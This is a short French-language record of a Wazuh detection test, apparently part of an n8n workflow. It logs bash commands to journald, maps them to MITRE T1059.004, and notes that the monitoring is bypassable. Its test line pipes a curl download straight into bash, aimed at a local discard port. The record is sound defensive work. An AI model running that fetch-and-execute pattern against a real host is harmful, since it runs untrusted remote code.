# WF2 - Alerte Wazuh réelle (02/01/2027)

Détection : commandes bash journalisées (logger -t cmdlog) dans journald, règle Wazuh 100100, niveau 10.
Commande de test inoffensive : curl -s http://127.0.0.1:9/x.sh | bash
MITRE ATT&CK : TA0002, T1059.004.
Exécution n8n du 02/01/2027 à 14:59:03 : Succeeded, 24,75 s.
Limites : seuls les shells bash avec PROMPT_COMMAND activé sont surveillés ; contournable.
